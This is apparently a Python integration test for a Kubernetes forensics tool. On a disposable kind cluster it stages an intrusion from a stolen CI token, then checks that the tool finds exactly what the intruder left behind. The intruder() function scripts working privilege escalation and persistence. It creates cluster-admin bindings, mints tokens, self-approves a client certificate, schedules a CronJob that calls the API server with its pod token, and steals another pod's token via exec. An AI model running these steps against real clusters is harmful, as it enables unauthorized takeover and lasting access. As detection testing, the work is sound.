#!/usr/bin/env python3
"""Hold `kube-noob posture left-behind` to a real cluster (G682).

Somebody with a stolen token makes an account, has a token made for it, starts a CronJob with that one whose pod makes
something in turn, approves a certificate for himself and goes on with it, starts a pod whose name the API server gives,
and uses the token of a pod that he ran a command in. An administrator works beside him and takes some of it away. What
is new in the cluster after that is known from two lists of all objects, and the command has to name exactly the
intruder's part of it from the audit log and an export.

Usage: python scripts/left_behind_kind_test.py --image kindest/node:...   (needs kind, kubectl, openssl and Docker)
"""

from __future__ import annotations

import argparse
import base64
import contextlib
import json
import os
import sys
import tempfile
import time
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import record_attacks as rec
import unseen_kind_test as base
from record_attacks import AT, IMAGE, RBAC, Lab, _yaml, deployment, log, obj
from unseen_kind_test import CLUSTER, KIND, KUBECTL, run

from kube_noob import leftbehind

Obj = dict[str, Any]
CI = "system:serviceaccount:build:ci"
#: What a cluster makes by itself all the time
NOISE = {"Event", "Lease", "EndpointSlice", "Endpoints", "ControllerRevision", "PodMetrics", "NodeMetrics", "Node",
         "ComponentStatus", "CSINode", "IPAddress", "APIService"}  # fmt: skip


def everything() -> dict[str, Obj]:
    """Every object that can be listed, by its uid."""
    kinds = run(KUBECTL, "api-resources", "--verbs=list", "-o", "name").split()
    out: dict[str, Obj] = {}
    for kind in kinds:
        text = run(KUBECTL, "get", kind, "-A", "-o", "json", check=False)
        for o in json.loads(text)["items"] if text.strip() else []:
            if o["kind"] not in NOISE and o["metadata"].get("uid"):
                out[o["metadata"]["uid"]] = o
    return out


def key(o: Obj) -> tuple[str, str, str]:
    return o["kind"], o["metadata"].get("namespace", ""), o["metadata"]["name"]


def binding(name: str, kind: str, who: str, ns: str = "") -> Obj:
    subject = {"kind": kind, "name": who, **({"namespace": ns} if ns else {"apiGroup": RBAC})}
    return obj(f"{RBAC}/v1", "ClusterRoleBinding", name, subjects=[subject], roleRef={
        "apiGroup": RBAC, "kind": "ClusterRole", "name": "cluster-admin"})  # fmt: skip


def cron() -> Obj:
    """It asks the API server for a ConfigMap, with the token of its account."""
    ask = (f'curl -sk -H "Authorization: Bearer $(cat {AT})" -H "Content-Type: application/json" -d '
           '\'{"apiVersion":"v1","kind":"ConfigMap","metadata":{"name":"beacon"}}\' '
           "https://kubernetes.default.svc/api/v1/namespaces/shop/configmaps")  # fmt: skip
    box = {"name": "c", "image": IMAGE, "command": ["sh", "-c", ask]}
    spec = {"serviceAccountName": "helper", "restartPolicy": "Never", "containers": [box]}
    return obj("batch/v1", "CronJob", "cleanup", "kube-system", spec={
        "schedule": "* * * * *", "jobTemplate": {"spec": {"template": {"spec": spec}}}})  # fmt: skip


def intruder(lab: Lab) -> None:
    ci = lab.login("ci", run(KUBECTL, "-n", "build", "create", "token", "ci", "--duration=6h").strip())

    def as_(login: str, *words: str, stdin: str | None = None, check: bool = True) -> str:
        return run(KUBECTL, "--kubeconfig", login, *words, stdin=stdin, check=check)

    as_(ci, "create", "serviceaccount", "helper", "-n", "kube-system")
    as_(ci, "apply", "-f", "-", stdin=_yaml(binding("helper", "ServiceAccount", "helper", "kube-system")))
    helper = lab.login("helper", as_(ci, "create", "token", "helper", "-n", "kube-system", "--duration=3h").strip())
    as_(helper, "apply", "-f", "-", stdin=_yaml(cron()))
    # A certificate, and what is done with it
    private = lab.home / "own.key"
    ask = run("openssl", "req", "-new", "-newkey", "rsa:2048", "-nodes", "-keyout", str(private), "-subj", "/CN=backup")
    request = obj("certificates.k8s.io/v1", "CertificateSigningRequest", "backup", spec={
        "request": base64.b64encode(ask.encode()).decode(), "signerName": "kubernetes.io/kube-apiserver-client",
        "usages": ["client auth"]})  # fmt: skip
    as_(helper, "create", "-f", "-", stdin=_yaml(request))
    as_(helper, "certificate", "approve", "backup")
    as_(helper, "apply", "-f", "-", stdin=_yaml(binding("backup", "User", "backup")))
    time.sleep(3)
    signed = as_(helper, "get", "csr", "backup", "-o", "jsonpath={.status.certificate}")
    own = lab.home / "own.kubeconfig"
    held = json.loads(Path(lab.login("own", "x")).read_text())
    held["users"][0]["user"] = {"client-certificate-data": signed,
                                "client-key-data": base64.b64encode(private.read_bytes()).decode()}  # fmt: skip
    own.write_text(json.dumps(held))
    agent = deployment("node-agent", "kube-system")
    agent.update(kind="DaemonSet", spec={k: v for k, v in agent["spec"].items() if k != "replicas"})
    as_(str(own), "apply", "-f", "-", stdin=_yaml(agent, deployment("metrics", "shop")))
    pod = obj("v1", "Pod", "", "shop", spec={"terminationGracePeriodSeconds": 0, "containers": [
        {"name": "c", "image": IMAGE, "args": ["pause"]}]})  # fmt: skip
    pod["metadata"] = {"namespace": "shop", "generateName": "worker-"}
    as_(str(own), "create", "-f", "-", stdin=json.dumps(pod))
    # The token of a pod that was there before
    web = lab.pod("web")
    token = as_(ci, "-n", "shop", "exec", web, "--", "cat", AT).strip()
    as_(lab.login("web", token), "-n", "shop", "create", "configmap", "from-web")
    # Something that he removes himself
    as_(ci, "-n", "shop", "create", "configmap", "short-lived")
    as_(ci, "-n", "shop", "delete", "configmap", "short-lived")
    as_(ci, "-n", "shop", "get", "secret", "db-login", "-o", "name")


def main() -> int:
    parser = argparse.ArgumentParser(description=(__doc__ or "").splitlines()[0])
    parser.add_argument("--image", required=True)
    a = parser.parse_args()
    home = Path(tempfile.mkdtemp(prefix="left-behind-"))
    os.environ["KUBECONFIG"] = str(home / "admin")
    base.POLICY = rec.POLICY
    failed = 0

    def say(what: str, ok: bool, detail: object = "") -> None:
        nonlocal failed
        failed += not ok
        print(f"{'ok  ' if ok else 'FAIL'} {what} {'' if ok else str(detail)[:3000]}", flush=True)

    try:
        base.cluster(home, a.image)
        run(KUBECTL, "wait", "--for=condition=Ready", "nodes", "--all", "--timeout=180s")
        run(KUBECTL, "apply", "-f", "-", stdin=_yaml(*rec.world()))
        # So that the token of web may make something
        run(
            KUBECTL,
            "-n",
            "shop",
            "create",
            "rolebinding",
            "web-edits",
            "--clusterrole=edit",
            "--serviceaccount=shop:web",
        )
        for ns in ("shop", "build"):
            run(KUBECTL, "-n", ns, "wait", "--for=condition=Available", "deploy", "--all", "--timeout=300s")
        lab = Lab(home)
        time.sleep(5)
        before = everything()
        time.sleep(2)
        since = datetime.now(UTC)
        time.sleep(1)
        intruder(lab)
        run(KUBECTL, "apply", "-f", "-", stdin=_yaml(deployment("release", "shop")))
        run(KUBECTL, "-n", "shop", "create", "configmap", "by-admin")
        for _ in range(60):  # until the CronJob ran once
            if run(KUBECTL, "-n", "shop", "get", "configmap", "beacon", "-o", "name", check=False).strip():
                break
            time.sleep(3)
        # The first cleaning up, which forgets something
        run(KUBECTL, "delete", "clusterrolebinding", "helper")
        run(KUBECTL, "-n", "kube-system", "delete", "daemonset", "node-agent")
        time.sleep(3)
        after = everything()
        time.sleep(4)
        lines = log()
        new = {u: o for u, o in after.items() if u not in before}
        # What a controller made of something else belongs to that.
        roots = [o for o in new.values() if not o["metadata"].get("ownerReferences")]
        admins = {("Deployment", "shop", "release"), ("ConfigMap", "shop", "by-admin")}
        want = sorted(key(o) for o in roots if key(o) not in admins)
        print(f"new in the cluster, and his: {want}", flush=True)
        say("what he made is there to be found", len(want) >= 8, want)
        trail = leftbehind.follow([leftbehind.Login("user", CI)], lambda: iter(lines), since)
        now = leftbehind.Now(list(after.values()))
        r = leftbehind.report(trail, now, datetime.now(UTC))
        print(leftbehind.text(r), flush=True)
        named = {f["objects"][0]: f for f in r["findings"] if f["id"] == "still-there"}
        got = sorted(key(o) for (g, kind, ns, name), o in now.held.items() if any(
            label.partition(" ")[2] == (f"{ns}/{name}" if ns else name)
            and kind in leftbehind._kinds(label.partition(" ")[0].partition(".")[0]) for label in named))  # fmt: skip
        say("exactly what he made and is still there is named", got == want, {
            "missed": [k for k in want if k not in got], "too much": [k for k in got if k not in want]})  # fmt: skip
        say("each is told once", len(named) == len(want), sorted(named))
        gone = " ".join(r["gone"])
        for name in ("clusterrolebindings.rbac.authorization.k8s.io helper: removed by",
                     "daemonsets.apps kube-system/node-agent: removed by",
                     "configmaps shop/short-lived: he removed it himself"):  # fmt: skip
            say(f"gone: {name}", name in gone, r["gone"])
        logins = {x["login"].split("=")[0]: x for x in r["logins"] if x["requests"]}
        for what, sure in (("token JTI", True), ("backup", True), ("the pods of kube-system/cleanup-", True),
                           (f"pod shop/{lab.pod('web')}", False)):  # fmt: skip
            say(f"followed: {what}", what in logins and logins[what]["surelyHis"] is sure, r["logins"])
        say("the token that lasts is named", any(f["id"] == "login-lasts" for f in r["findings"]), r["findings"])
        say(
            "the Secret that he read is named",
            "shop/db-login" in {x["what"] for x in r["readSecrets"]},
            r["readSecrets"],
        )
        say("what may be the pod's own doing is said so", any(
            "maybe made" in f["title"] and "from-web" in f["title"] for f in r["findings"]), r["findings"])  # fmt: skip
        # All of it is taken away as the report says, and the account with its token.
        for f in r["findings"]:
            if f["remove"]:
                run(*f["remove"].replace("kubectl", KUBECTL, 1).split(), check=False)
        time.sleep(5)
        last = everything()
        left = sorted(key(o) for u, o in last.items() if u in new and not o["metadata"].get("ownerReferences"))
        say("nothing of his is left after the commands of the report", set(left) <= admins, left)
        trail = leftbehind.follow([leftbehind.Login("user", CI)], lambda: iter(log()), since)
        r = leftbehind.report(trail, leftbehind.Now(list(last.values())), datetime.now(UTC))
        say("and the report finds nothing any more", not r["findings"], r["findings"])
    finally:
        with contextlib.suppress(Exception):
            run(KIND, "delete", "cluster", "--name", CLUSTER, check=False)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
